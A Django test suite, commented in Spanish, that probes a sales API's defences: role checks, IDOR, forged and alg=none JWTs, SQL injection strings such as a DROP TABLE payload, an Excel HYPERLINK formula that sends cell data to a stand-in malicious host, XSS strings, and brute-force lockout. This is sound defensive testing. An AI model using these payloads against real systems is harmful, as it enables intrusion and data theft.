"""PRUEBAS DE SEGURIDAD (ES3): control de acceso por rol, IDOR, JWT manipulado, inyección SQL,
inyección de fórmulas en Excel, contenido HTML en nombres, fuerza bruta y pantalla de instalación."""
import base64
import json
from datetime import timedelta
from io import BytesIO
from unittest import mock

from django.core.cache import cache
from django.db import connection
from django.utils import timezone
from openpyxl import load_workbook
from rest_framework.test import APIClient
from rest_framework_simplejwt.tokens import AccessToken, RefreshToken

from usuarios.models import Usuario

from .base import CLAVE, BaseES3


def hoy():
    return timezone.localdate().isoformat()


class S01ControlDeAcceso(BaseES3):
    def test_s01_recepcionista_y_especialista_no_entran_a_funciones_de_administradora(self):
        """S-01 Roles: recepcionista y especialista reciben 403 en reportes, usuarios, locales y precios"""
        rutas = [
            ("get", "/api/reportes/resumen/", {"local_id": self.mall.pk}),
            ("get", "/api/reportes/excel/", {"local_id": self.mall.pk}),
            ("get", "/api/reportes/pdf/", {"local_id": self.mall.pk}),
            ("get", "/api/usuarios/", None),
            ("post", "/api/usuarios/", {"nombre": "X", "email": "x@es3.test", "rol": "ADMIN", "clave": CLAVE}),
            ("post", "/api/locales/", {"nombre": "Local falso", "ubicacion": "X"}),
            ("patch", f"/api/catalogo/precios/{self.manicura.pk}/", {"precio_base": 1}),
            ("post", "/api/ventas/clave-anulacion/", {"clave": "123456", "repetir_clave": "123456"}),
        ]
        for usuario in (self.recep, self.camila):
            api = self.como(usuario)
            for metodo, url, datos in rutas:
                r = getattr(api, metodo)(url, datos, format=None if metodo == "get" else "json")
                self.assertEqual(r.status_code, 403, f"{usuario.rol} {metodo.upper()} {url} -> {r.status_code}")
        self.assertFalse(Usuario.objects.filter(email="x@es3.test").exists())
        self.manicura.refresh_from_db()
        self.assertEqual(self.manicura.precio, 20000)


class S02Idor(BaseES3):
    def test_s02_recepcionista_no_ve_ventas_ni_boletas_de_otro_local(self):
        """S-02 IDOR: la recepcionista del Centro no puede leer la venta ni la boleta del Mall cambiando el id"""
        venta = self.vender([{"item": self.manicura, "cantidad": 1}])
        api = self.como(self.recep_centro)
        self.assertIn(api.get(f"/api/ventas/{venta.pk}/").status_code, (403, 404))
        self.assertIn(api.get(f"/api/ventas/{venta.pk}/boleta/").status_code, (403, 404))
        datos = api.get("/api/ventas/").data
        ids = [v["id"] for v in (datos["results"] if isinstance(datos, dict) else datos)]
        self.assertNotIn(venta.pk, ids)


class S03Jwt(BaseES3):
    def _get(self, token):
        c = APIClient()
        c.credentials(HTTP_AUTHORIZATION=f"Bearer {token}")
        return c.get("/api/reportes/resumen/", {"local_id": self.mall.pk}).status_code

    def test_s03_token_vencido_alterado_alg_none_y_refresh_como_access(self):
        """S-03 JWT: token vencido, con rol alterado, con alg=none o un refresh usado como access => 401"""
        bueno = AccessToken.for_user(self.admin)
        self.assertEqual(self._get(str(bueno)), 200)
        vencido = AccessToken.for_user(self.admin)
        vencido.set_exp(lifetime=-timedelta(minutes=1))
        cab, cuerpo, firma = str(AccessToken.for_user(self.recep)).split(".")
        datos = json.loads(base64.urlsafe_b64decode(cuerpo + "=="))
        datos["user_id"] = str(self.admin.pk)
        alterado = ".".join([cab, base64.urlsafe_b64encode(json.dumps(datos).encode()).decode().rstrip("="),
                             firma])
        none = ".".join([base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("="),
                         base64.urlsafe_b64encode(json.dumps(datos).encode()).decode().rstrip("="), ""])
        refresh = str(RefreshToken.for_user(self.admin))
        for nombre, token in [("vencido", vencido), ("alterado", alterado), ("alg none", none),
                              ("refresh", refresh), ("basura", "abc.def.ghi")]:
            self.assertEqual(self._get(token), 401, nombre)

    def test_s03b_usuario_desactivado_pierde_acceso_con_su_token(self):
        """S-03b Un token emitido antes de desactivar la cuenta deja de servir"""
        token = AccessToken.for_user(self.recep)
        self.recep.is_active = False
        self.recep.save()
        c = APIClient()
        c.credentials(HTTP_AUTHORIZATION=f"Bearer {token}")
        self.assertEqual(c.get("/api/ventas/").status_code, 401)


class S04InyeccionSql(BaseES3):
    def test_s04_parametros_con_sql_se_rechazan_y_la_base_sigue_intacta(self):
        """S-04 Inyección SQL en local_id, desde, hasta y búsqueda: 400 y tablas intactas"""
        api = self.como(self.admin)
        cargas = ["1 OR 1=1", "1; DROP TABLE ventas_registrodeventa;--", "1' OR '1'='1", "1 UNION SELECT 1--"]
        for carga in cargas:
            for campo in ("local_id", "desde", "hasta"):
                p = {"local_id": self.mall.pk, "desde": hoy(), "hasta": hoy(), campo: carga}
                for ruta in ("resumen", "excel", "pdf"):
                    cache.clear()  # el límite de 20 descargas por minuto no es lo que se prueba aquí
                    self.assertEqual(api.get(f"/api/reportes/{ruta}/", p).status_code, 400, (ruta, campo, carga))
        r = api.get("/api/catalogo/precios/", {"q": "' OR 1=1--"})
        self.assertLess(r.status_code, 500)
        tablas = connection.introspection.table_names()
        self.assertIn("ventas_registrodeventa", tablas)
        self.assertIn("usuarios_usuario", tablas)


class S05FormulaExcel(BaseES3):
    def test_s05_nombre_con_formula_no_se_ejecuta_en_el_excel(self):
        """S-05 Inyección de fórmulas (CSV/Excel injection) con el nombre del servicio «Otro»"""
        carga = '=HYPERLINK("http://sitio-malicioso.test/?d="&A1,"Ver detalle")'
        api = self.como(self.recep)
        r = api.post("/api/ventas/", {"metodo_pago": "EFECTIVO", "detalles": [
            {"item": self.otro.pk, "cantidad": 1, "trabajador": self.camila.pk, "precio_manual": 1000,
             "nombre_manual": carga[:100]}]}, format="json")
        self.assertEqual(r.status_code, 201, r.data)
        x = self.como(self.admin).get("/api/reportes/excel/",
                                      {"local_id": self.mall.pk, "desde": hoy(), "hasta": hoy()})
        libro = load_workbook(BytesIO(x.content))
        celdas = [c for h in libro.worksheets for fila in h.iter_rows() for c in fila
                  if isinstance(c.value, str) and "sitio-malicioso" in c.value]
        self.assertTrue(celdas, "la carga no llegó al Excel")
        formulas = [f"{c.parent.title}!{c.coordinate}" for c in celdas if c.data_type == "f"]
        self.assertEqual(formulas, [], f"El Excel guarda el nombre como FÓRMULA en {formulas}")


class S06ContenidoHtml(BaseES3):
    def test_s06_nombre_con_html_se_guarda_como_texto_y_la_boleta_no_falla(self):
        """S-06 Nombre con HTML/JS (<script>, <img onerror>): se guarda como texto y la boleta y el PDF se generan"""
        carga = '<img src=x onerror=alert(1)><script>alert(2)</script>'
        venta = self.vender([{"item": self.otro, "cantidad": 1, "trabajador": self.camila,
                              "precio_manual": 1000, "nombre_manual": carga}])
        api = self.como(self.admin)
        self.assertEqual(api.get(f"/api/ventas/{venta.pk}/boleta/").status_code, 200)
        p = {"local_id": self.mall.pk, "desde": hoy(), "hasta": hoy()}
        self.assertEqual(api.get("/api/reportes/pdf/", p).status_code, 200)
        r = api.get("/api/reportes/resumen/", p)
        self.assertEqual(r.data["servicios"][0]["nombre"], carga)  # React lo muestra escapado (texto)


class S06bTextoComun(BaseES3):
    def test_s06b_nombre_escrito_sin_mala_intencion_no_rompe_el_pdf(self):
        """S-06b Disponibilidad: un nombre «Otro» común como «Promo <b>2x1» no debe impedir el reporte PDF"""
        self.vender([{"item": self.otro, "cantidad": 1, "trabajador": self.camila,
                      "precio_manual": 1000, "nombre_manual": "Promo <b>2x1"}])
        r = self.como(self.admin).get("/api/reportes/pdf/",
                                      {"local_id": self.mall.pk, "desde": hoy(), "hasta": hoy()})
        self.assertEqual(r.status_code, 200)


class S07FuerzaBruta(BaseES3):
    def test_s07_login_bloquea_al_sexto_intento(self):
        """S-07 Fuerza bruta en /api/login/: 429 desde el 6.º intento y la clave correcta tampoco entra"""
        c = APIClient()
        codigos = [c.post("/api/login/", {"email": self.admin.email, "password": f"mala{i}"},
                          format="json").status_code for i in range(6)]
        self.assertTrue(all(x in (400, 401) for x in codigos[:5]), codigos)
        self.assertEqual(codigos[5], 429)
        self.assertEqual(c.post("/api/login/", {"email": self.admin.email, "password": CLAVE},
                                format="json").status_code, 429)

    def test_s07b_clave_debil_rechazada(self):
        """S-07b Política de contraseñas: la administradora no puede crear cuentas con claves débiles"""
        api = self.como(self.admin)
        for debil in ("123456", "password", "admin2026", "antonia"):
            r = api.post("/api/usuarios/", {"nombre": "Antonia", "email": f"{debil}@es3.test", "rol": "RECEP",
                                            "local": self.mall.pk, "clave": debil}, format="json")
            self.assertEqual(r.status_code, 400, debil)


class S09LimiteDescargas(BaseES3):
    def test_s09_limite_de_descargas_por_minuto(self):
        """S-09 Disponibilidad: más de 20 descargas de Excel/PDF por minuto de una misma cuenta => 429"""
        api = self.como(self.admin)
        p = {"local_id": self.mall.pk, "desde": hoy(), "hasta": hoy()}
        codigos = [api.get("/api/reportes/pdf/", p).status_code for _ in range(21)]
        self.assertEqual(codigos[:20], [200] * 20)
        self.assertEqual(codigos[20], 429)
        self.assertEqual(api.get("/api/reportes/resumen/", p).status_code, 200)  # la pantalla sigue funcionando


class S08Instalacion(BaseES3):
    @mock.patch.dict("os.environ", {"CODIGO_INSTALACION": "codigo-secreto-servidor"})
    def test_s08_instalacion_cerrada_no_revela_si_el_codigo_es_correcto(self):
        """S-08 /api/instalacion/ con usuarios existentes: debe responder 403 sin validar el código"""
        datos = {"nombre": "Intrusa", "email": "intrusa@es3.test", "clave": CLAVE, "repetir_clave": CLAVE}
        malo = APIClient().post("/api/instalacion/", {**datos, "codigo": "otro"}, format="json")
        self.assertFalse(Usuario.objects.filter(email="intrusa@es3.test").exists())
        self.assertEqual(malo.status_code, 403,
                         f"Con la instalación cerrada responde {malo.status_code}: {malo.data} "
                         "(sirve para adivinar el código)")
